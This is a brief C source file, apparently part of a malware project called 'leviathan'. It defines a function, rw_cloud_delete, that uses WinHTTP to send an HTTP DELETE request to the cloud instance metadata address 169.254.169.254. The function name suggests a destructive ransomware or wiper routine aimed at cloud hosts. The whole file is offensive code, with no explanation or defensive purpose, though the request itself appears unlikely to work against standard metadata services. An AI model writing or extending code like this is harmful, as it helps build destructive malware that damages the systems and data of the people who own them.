#include "../include/leviathan.h"
void rw_cloud_delete(void){HINTERNET h=WinHttpOpen(L"Leviathan/Omega",0,0,0,0);HINTERNET c=WinHttpConnect(h,L"169.254.169.254",80,0);HINTERNET r=WinHttpOpenRequest(c,L"DELETE",L"/latest/meta-data/",0,0,0,0);WinHttpSendRequest(r,0,0,0,0,0,0);WinHttpReceiveResponse(r,0);WinHttpCloseHandle(r);WinHttpCloseHandle(c);WinHttpCloseHandle(h);}
